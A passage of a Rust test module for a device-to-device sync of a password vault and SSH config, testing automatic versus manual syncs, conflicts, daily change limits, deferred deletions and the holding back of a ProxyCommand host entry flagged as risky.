                .filter(|id| side.real_vault().entry(id).unwrap().summary.in_trash)
                .count()
        };
        assert_eq!(in_bin(&right), 0);
        right.decisions.delete = true;
        let ((right_sum, right), _) = sync(right, left);
        assert_eq!(right_sum.vault.logins.removed, 6);
        assert_eq!(in_bin(&right), 6);
    }

    fn auto(left: Script, right: Script) -> ((PairingPhase, Script), (PairingPhase, Script)) {
        talk(left, right, Purpose::AutoSync)
    }

    /// `side` with automatic sync on, as after a sync that showed the
    /// other device knows them.
    fn on(mut side: Script) -> Script {
        side.auto_on = true;
        side.sync_state.lock().unwrap().knows_auto = Some(true);
        side
    }

    fn retitle(side: &Script, id: &str, to: &str) {
        side.real_vault()
            .update_entry(
                id,
                &crate::vault::EntryInput {
                    title: to.into(),
                    ..crate::vault::EntryInput::default()
                },
            )
            .unwrap();
    }

    /// The reviews a side showed its user.
    fn reviews(side: &Script) -> Vec<Review> {
        side.shown
            .lock()
            .unwrap()
            .iter()
            .filter_map(|(_, phase)| match phase {
                PairingPhase::Decide { review } => Some(review.clone()),
                _ => None,
            })
            .collect()
    }

    fn waits(side: &Script) -> Option<Waits> {
        side.sync_state.lock().unwrap().waits.clone()
    }

    const RISKY: &str = "Host c\n    HostName 10.0.0.3\n    ProxyCommand ssh -W %h:%p bastion\n";

    #[test]
    fn an_automatic_sync_writes_what_needs_nobody_and_leaves_the_rest_for_a_sync_by_hand() {
        let (_dir, left, right, mail) = vault_pair();
        let ((_, left), (_, right)) = sync(left, right);
        let (mut left, right) = (on(left), on(right));
        // A conflict, a risky host, and a login only one side added.
        retitle(&left, &mail, "Mail (left)");
        retitle(&right, &mail, "Mail (right)");
        set(&right, &format!("{RIGHT}\n{RISKY}"));
        let blog = add_login(&right, "Blog");
        // Whatever this user would choose, nobody is asked.
        left.decisions = SyncDecisions {
            vault_theirs: vec![mail.clone()],
            apply: vec!["c".into()],
            ..SyncDecisions::default()
        };
        let ((left_end, left), (right_end, right)) = auto(left, right);
        let (left_sum, right_sum) = (synced(&left_end), synced(&right_end));
        assert_eq!(left_sum.vault.logins.added, 1);
        assert_eq!(title(&left, &blog).as_deref(), Some("Blog"));
        assert_eq!((left_sum.conflicts, right_sum.conflicts), (1, 1));
        assert_eq!((left_sum.deferred, right_sum.deferred_there), (1, 1));
        assert_eq!(title(&left, &mail).as_deref(), Some("Mail (left)"));
        assert_eq!(title(&right, &mail).as_deref(), Some("Mail (right)"));
        assert!(!left.config_text().contains("Host c"));
        assert!(reviews(&left).is_empty() && reviews(&right).is_empty());
        assert!(left.asked_risky.lock().unwrap().is_empty());
        // What waits is kept on both, for each device's row.
        let (here, there) = (waits(&left).unwrap(), waits(&right).unwrap());
        assert_eq!((here.conflicts, here.here, here.there), (1, 1, 0));
        assert_eq!((there.conflicts, there.here, there.there), (1, 0, 1));

        // A sync by hand from here shows exactly what waited.
        let mut left = left;
        left.decisions = SyncDecisions {
            vault_theirs: vec![mail.clone()],
            apply: vec!["c".into()],
            ..SyncDecisions::default()
        };
        let ((left_end, left), (_, right)) = sync_end(left, right);
        let review = reviews(&left).pop().expect("a review");
        let ids = |conflicts: &[VaultConflict]| -> Vec<String> {
            conflicts.iter().map(|c| c.id.clone()).collect()
        };
        assert_eq!(ids(&review.vault.conflicts), std::slice::from_ref(&mail));
        assert_eq!(
            review
                .risky
                .iter()
                .map(|r| r.id.as_str())
                .collect::<Vec<_>>(),
            ["c"]
        );
        assert!(review.conflicts.is_empty() && review.deletions.is_empty());
        assert_eq!(synced(&left_end).deferred, 0);
        assert_eq!(title(&left, &mail).as_deref(), Some("Mail (right)"));
        assert!(left.config_text().contains("Host c"));
        assert_eq!((waits(&left), waits(&right)), (None, None));
    }

    /// [`talk`] by hand, each end as it is.
    fn sync_end(left: Script, right: Script) -> ((PairingPhase, Script), (PairingPhase, Script)) {
        talk(left, right, Purpose::Sync)
    }

    #[test]
    fn deletions_past_the_daily_limit_wait_on_the_side_that_connects_automatically() {
        let (_dir, left, right, _) = vault_pair();
        let doomed: Vec<String> = (0..7)
            .map(|n| add_login(&right, &format!("Old {n}")))
            .collect();
        let ((_, left), (_, right)) = sync(left, right);
        for id in &doomed {
            right.real_vault().trash_entry(id).unwrap();
        }
        let ((left_end, left), (right_end, _)) = auto(on(left), on(right));
        assert_eq!(synced(&left_end).deferred, 7);
        assert_eq!(synced(&right_end).deferred_there, 7);
        assert!(
            doomed
                .iter()
                .all(|id| !left.real_vault().entry(id).unwrap().summary.in_trash)
        );
        assert_eq!(reviews(&left).len(), 0);
        assert_eq!(waits(&left).map(|waits| waits.here), Some(7));
    }

    #[test]
    fn an_automatic_sync_ends_after_the_hellos_unless_both_have_it_on() {
        let ((left_end, left), (right_end, right)) = auto(
            on(Script::own("alice", "s", LEFT)),
            Script::own("bob", "s", RIGHT),
        );
        let off = PairingPhase::Failed {
            reason: PairingFailure::AutoOff,
        };
        assert_eq!((&left_end, &right_end), (&off, &off));
        // Nothing went past the `Hello`s on either side.
        let before = SyncState {
            knows_auto: Some(true),
            ..SyncState::default()
        };
        assert_eq!(*left.sync_state.lock().unwrap(), before);
        assert_eq!(*right.sync_state.lock().unwrap(), SyncState::default());
        for side in [&left, &right] {
            assert_eq!(records(side).len(), 0);
            assert!(
                !side
                    .shown
                    .lock()
                    .unwrap()
                    .iter()
                    .any(|(_, phase)| matches!(phase, PairingPhase::Syncing { .. }))
            );
        }
        assert!(!left.config_text().contains("Host b"));
        assert!(!right.config_text().contains("Host a"));
        // By hand, they sync whether it is on or off; on there too,
        // automatically.
        let ((_, left), (_, right)) = sync(left, on(right));
        assert!(right.config_text().contains("Host a"));
        let ((left_end, _), (right_end, _)) = auto(left, right);
        assert!(
            matches!(left_end, PairingPhase::Synced { .. }),
            "{left_end:?}"
        );
        assert!(
            matches!(right_end, PairingPhase::Synced { .. }),
            "{right_end:?}"
        );
    }

    fn auto_off() -> PairingPhase {
        PairingPhase::Failed {
            reason: PairingFailure::AutoOff,
        }
    }

    #[test]
    fn a_device_not_heard_from_since_this_version_is_neither_yes_nor_no() {
        // As kept before: nothing said of automatic syncs.
        let kept = serde_json::to_string(&SyncState::default()).unwrap();
        assert!(!kept.contains("knows"));
        let read: SyncState = serde_json::from_str(&kept).unwrap();
        assert_eq!(read.knows_auto, None);
        // A no is kept as a no, apart from not knowing.
        for knows in [Some(false), Some(true)] {
            let state = SyncState {
                knows_auto: knows,
                ..SyncState::default()
            };
            let read: SyncState =
                serde_json::from_str(&serde_json::to_string(&state).unwrap()).unwrap();
            assert_eq!(read.knows_auto, knows);
        }
    }

    #[test]
    fn an_automatic_sync_goes_only_to_a_device_that_said_it_knows_them() {
        // Not synced since both updated: it ends before this side says
        // anything, and the other shows nothing.
        let mut left = Script::own("alice", "s", LEFT);
        left.auto_on = true;
        let ((left_end, left), (right_end, right)) = auto(left, on(Script::own("bob", "s", RIGHT)));
        assert_eq!(left_end, auto_off());
        assert!(matches!(right_end, PairingPhase::Failed { .. }));
        assert_eq!(right.shown.lock().unwrap().len(), 0);
        assert_eq!(records(&right).len(), 0);
        assert!(!right.config_text().contains("Host a"));
        // A sync by hand, from either side, says it on both.
        let ((_, right), (_, left)) = sync(right, left);
        assert_eq!(left.sync_state.lock().unwrap().knows_auto, Some(true));
        assert_eq!(right.sync_state.lock().unwrap().knows_auto, Some(true));
        set(
            &left,
            &format!("{}Host z\n    HostName 10.0.0.9\n", left.config_text()),
        );
        let ((left_end, _), (_, right)) = auto(left, right);
        assert_eq!(synced(&left_end).deferred_there, 0);
        assert!(right.config_text().contains("Host z"));
    }

    /// An automatic sync from `left` to a version before them, which takes
    /// it for one by hand: how it ended, and whether that version heard
    /// anything.
    fn auto_to_an_older_version(left: Script) -> (PairingPhase, Script, bool) {
        use crate::p2p::connection::pipe;
        use crate::p2p::protocol::{AUTO_SYNC, Own, VERSION, VaultState, features};
        use crate::p2p::{Identity, Message, accept_own, connect_own};

        let keys = left.own_keys();
        let key = keys[0].clone();
        let (stream, theirs) = pipe();
        let older_key = Identity::generate().unwrap();
        let peer = older_key.public();
        let older = std::thread::spawn(move || {
            let mut session = accept_own(theirs, &older_key, &keys).unwrap();
            let heard = session.recv().is_ok();
            if heard {
                let _ = session.send(&Message::Hello {
                    version: VERSION,
                    name: "bob".into(),
                    known: true,
                    own: Some(Own {
                        intent: None,
                        vault: VaultState::Missing,
                        entries: None,
                        auto: false,
                    }),
                    features: features()
                        .into_iter()
                        .filter(|feature| feature != AUTO_SYNC)
                        .collect(),
                });
            }
            heard
        });
        let mut session = connect_own(stream, &Identity::generate().unwrap(), &key, peer).unwrap();
        let end = super::super::conversation(&mut session, &left, Some(Purpose::AutoSync));
        drop(session);
        (end, left, older.join().unwrap())
    }

    #[test]
    fn a_hello_without_automatic_syncs_ends_one_and_none_goes_there_again() {
        // It knew them at the last sync, and has an older version since.
        let (end, left, heard) = auto_to_an_older_version(on(Script::own("alice", "s", LEFT)));
        assert_eq!(end, auto_off());
        assert!(heard);
        assert_eq!(left.sync_state.lock().unwrap().knows_auto, Some(false));
        // The next ends before its `Hello`: that version hears nothing.
        let (end, _, heard) = auto_to_an_older_version(left);
        assert_eq!(end, auto_off());
        assert!(!heard);
    }

    /// `n` hosts named `prefix` and a number.
    fn many_hosts(prefix: &str, n: usize) -> String {
        use std::fmt::Write as _;
        (0..n).fold(String::new(), |mut text, i| {
            let _ = writeln!(
                text,
                "Host {prefix}{i}\n    HostName 10.1.{}.{}",
                i / 200,
                i % 200 + 1
            );
            text
        })
    }

    fn unattended(side: &Script) -> u32 {
        side.sync_state
            .lock()
            .unwrap()
            .unattended
            .iter()
            .map(|(_, n)| n)
            .sum()
    }

    #[test]
    fn past_a_hundred_items_a_day_the_side_that_answers_holds_a_whole_sync() {
        // Started by hand on the left: the right, which answers, counts
        // what it writes; the left's own sync doesn't count.
        let ((left_sum, left), (right_sum, right)) = sync(
            Script::own("alice", "s", &many_hosts("a", 60)),
            Script::own("bob", "s", RIGHT),
        );
        assert_eq!((left_sum.added, right_sum.added), (1, 60));
        assert_eq!((unattended(&left), unattended(&right)), (0, 60));
        // Fifty more the same day would pass it: none of them is written.
        set(
            &left,
            &format!("{}{}", left.config_text(), many_hosts("b", 50)),
        );
        let ((left_sum, left), (right_sum, right)) = sync(left, right);
        assert_eq!((right_sum.added, right_sum.deferred), (0, 50));
        assert_eq!(left_sum.deferred_there, 50);
        assert!(!right.config_text().contains("Host b0"));
        assert_eq!(unattended(&right), 60);
        assert_eq!(waits(&right).map(|waits| waits.here), Some(50));
        assert!(
            records(&right)
                .iter()
                .all(|record| record.hosts.len() != 50)
        );
        // Its user syncs from there: they all come, and nothing waits.
        let ((right_sum, right), _) = sync(right, left);
        assert_eq!(right_sum.added, 50);
        assert!(right.config_text().contains("Host b49"));
        assert_eq!(waits(&right), None);
        assert_eq!(unattended(&right), 60);
    }

    #[test]
    fn past_a_hundred_items_an_automatic_sync_holds_on_the_side_that_connects_too() {
        let ((left_end, left), (right_end, _)) = auto(
            on(Script::own("alice", "s", LEFT)),
            on(Script::own("bob", "s", &many_hosts("h", 101))),
        );
        let (left_sum, right_sum) = (synced(&left_end), synced(&right_end));
        assert_eq!((left_sum.added, left_sum.deferred), (0, 101));
        assert_eq!(right_sum.added, 1);
        assert!(!left.config_text().contains("Host h0"));
        assert_eq!(unattended(&left), 0);
        // Kept but unreadable, it counts at the limit for a day: one more
        // waits too, and that is kept.
        let mut right = on(Script::own("bob", "s", RIGHT));
        right.unattended_unreadable = true;
        let ((_, _), (right_end, right)) = sync_end(Script::own("alice", "s", LEFT), right);
        assert_eq!(synced(&right_end).deferred, 1);
        assert_eq!(unattended(&right), 100);
    }

    #[test]
    fn a_held_sync_leaves_the_vault_as_it_was() {
        let (_dir, left, right, mail) = vault_pair();
        let ((_, mut left), (_, right)) = sync(left, right);
        retitle(&left, &mail, "Mail (left)");
        retitle(&right, &mail, "Mail (right)");
        set(
            &left,
            &format!("{}{}", left.config_text(), many_hosts("h", 101)),
        );
        let versions = right.real_vault().entry(&mail).unwrap().history_len;
        let saves = right.vault_saves.lock().unwrap().len();
        // The left's user takes the right's version: on the right, where
        // it is held, the left's doesn't go among the earlier ones, and
        // the conflict is settled all the same.
        left.decisions.vault_theirs = vec![mail.clone()];
        let ((left_sum, left), (right_sum, right)) = sync(left, right);
        assert_eq!(right_sum.deferred, 101);
        assert_eq!(left_sum.deferred_there, 101);
        assert_eq!(waits(&right).map(|waits| waits.here), Some(101));
        assert_eq!(title(&left, &mail).as_deref(), Some("Mail (right)"));
        assert_eq!(
            right.real_vault().entry(&mail).unwrap().history_len,
            versions
        );
        assert_eq!(right.vault_saves.lock().unwrap().len(), saves);
        assert!(!right.config_text().contains("Host h0"));
        let record = records(&right).pop().expect("a record");
        let settled = record.conflicts.iter().find(|c| c.id == mail).unwrap();
        assert_eq!(settled.settled, Settled::Mine);
        // Its user syncs: the hosts come, and no conflict is left.
        let ((right_sum, right), _) = sync(right, left);
        assert_eq!((right_sum.added, right_sum.conflicts), (101, 0));
        assert_eq!(waits(&right), None);
    }

    #[test]
    fn counts_dated_ahead_of_the_clock_count_from_now() {
        use super::super::SyncStore as _;

        let now = OffsetDateTime::now_utc().unix_timestamp();
        let side = Script::own("bob", "s", RIGHT);
        let ahead = vec![(now + 10 * DELETION_WINDOW, 100)];
        side.sync_unattended(&ahead).unwrap();
        side.sync_unasked(&ahead).unwrap();
        for counts in [super::unattended(&side), super::unasked(&side)] {
            let [(when, 100)] = counts[..] else {
                panic!("{counts:?}")
            };
            assert!((now..now + 60).contains(&when));
        }
        // Kept so: a day on, they no longer count.
        let state = side.sync_state.lock().unwrap();
        assert!(state.unattended[0].0 <= now + 60 && state.unasked[0].0 <= now + 60);
        assert_eq!(recent(&state.unattended, now + DELETION_WINDOW + 60), 0);
    }

    #[test]
    fn the_copies_crossing_show_how_far_they_are() {
        assert_eq!(
            [half(0, 0), half(0, 9), half(3, 4), half(9, 9)],
            [0, 0, 37, 50]
        );
        assert_eq!(half(u64::MAX, u64::MAX), 50);

        let percents = |side: &Script| -> Vec<u8> {
            let phases = side.shown.lock().unwrap();
            let percent = |phase: &PairingPhase| match phase {
                PairingPhase::Syncing { percent } => *percent,
                _ => None,
            };
            phases.iter().filter_map(|(_, p)| percent(p)).collect()
        };
        let (_dir, left, right, mail) = vault_pair();
        // Alike: no copy crosses, and nothing is said of one.
        let ((_, left), (_, right)) = sync(left, right);
        assert!(percents(&left).is_empty() && percents(&right).is_empty());

        retitle(&left, &mail, "Mail (new)");
        let ((_, left), (_, right)) = sync(left, right);
        for side in [&left, &right] {
            let percents = percents(side);
            assert!(percents.contains(&50), "{percents:?}");
            assert_eq!(percents.last(), Some(&100));
            assert!(percents.is_sorted_by(|a, b| a < b), "{percents:?}");
        }
    }

    #[test]
    fn no_copy_crosses_between_alike_vaults() {
        let (_dir, left, right, mail) = vault_pair();
        let copies = |side: &Script| *side.vault_copies.lock().unwrap();
        let snapshot = |side: &Script| side.sync_state.lock().unwrap().vault.clone();
        // Copies of one vault: alike from the start.
        let ((left_sum, left), (right_sum, right)) = sync(left, right);
        assert_eq!((copies(&left), copies(&right)), (0, 0));
        assert_eq!((left_sum.vault_off, right_sum.vault_off), (None, None));
        assert!(snapshot(&left).base.items.contains_key(&mail));
        assert_eq!(
            snapshot(&left).base.items.keys().collect::<Vec<_>>(),
            snapshot(&right).base.items.keys().collect::<Vec<_>>()
        );
        // One entry changed on one side: the copies cross, and it goes.
        retitle(&left, &mail, "Mail (new)");
        let ((_, left), (right_sum, right)) = sync(left, right);
        assert_eq!((copies(&left), copies(&right)), (1, 1));
        assert_eq!(right_sum.vault.logins.changed, 1);
        assert_eq!(title(&right, &mail).as_deref(), Some("Mail (new)"));
        // The echo of it finds them alike: a handshake and two manifests.
        let (left_base, right_base) = (snapshot(&left), snapshot(&right));
        let ((left_sum, left), (_, right)) = sync(left, right);
        assert_eq!((copies(&left), copies(&right)), (1, 1));
        assert_eq!(left_sum.vault, VaultCounts::default());
        assert_eq!((snapshot(&left), snapshot(&right)), (left_base, right_base));
        // Hosts still go both ways meanwhile.
        set(
            &right,
            &format!("{}Host z\n    HostName 10.0.0.9\n", right.config_text()),
        );
        let ((left_sum, _), _) = sync(left, right);
        assert_eq!(left_sum.added, 1);
    }

    #[test]
    fn vaults_are_alike_only_when_both_manifests_say_so() {
        let with = |digest: Option<&str>| Manifest {
            vault: digest.map(str::to_owned),
            ..Manifest::default()
        };
        assert!(alike(&with(Some("d")), &with(Some("d"))));
        assert!(!alike(&with(Some("d")), &with(Some("e"))));
        // A version before it sends none: the copies cross as before.
        assert!(!alike(&with(Some("d")), &with(None)));
        assert!(!alike(&with(None), &with(None)));
    }

    #[test]
    fn an_automatic_sync_keeps_a_record_only_where_it_changed_something() {
        let (_dir, left, right, _) = vault_pair();
        // The same hosts on both: only the login goes, to the left.
        set(&right, LEFT);
        let blog = add_login(&right, "Blog");
        let ((left_end, left), (right_end, right)) = auto(on(left), on(right));
        let kept = records(&left);
        assert_eq!(kept.len(), 1);
        assert!(kept[0].auto && kept[0].initiator);
        assert!(kept[0].vault.iter().any(|item| item.id == blog));
        assert_eq!(synced(&left_end).record, Some(kept[0].id.clone()));
        // Nothing changed on the right: nothing to undo there.
        assert_eq!(records(&right).len(), 0);
        assert_eq!(synced(&right_end).record, None);
        // Its save went in the rotation of automatic syncs' backups.
        assert_eq!(*left.vault_saves.lock().unwrap(), [true]);
        let backups = &left.real.as_ref().unwrap().1;
        assert_eq!(fsutil_autos(backups), 1);
        // Nothing changed since: no record, on either side.
        let ((_, left), (_, right)) = auto(left, right);
        assert_eq!((records(&left).len(), records(&right).len()), (1, 0));
        // By hand, the side that only gave keeps one, as before.
        set(
            &left,
            &format!("{}Host z\n    HostName 10.0.0.9\n", left.config_text()),
        );
        let ((_, left), (_, right)) = sync(left, right);
        assert_eq!((records(&left).len(), records(&right).len()), (2, 1));
        assert_eq!(
            records(&left).iter().filter(|record| !record.auto).count(),
            1
        );
    }

    fn fsutil_autos(backups: &std::path::Path) -> usize {
        crate::fsutil::list_auto_backups(backups, "vault.kdbx").len()
    }
}
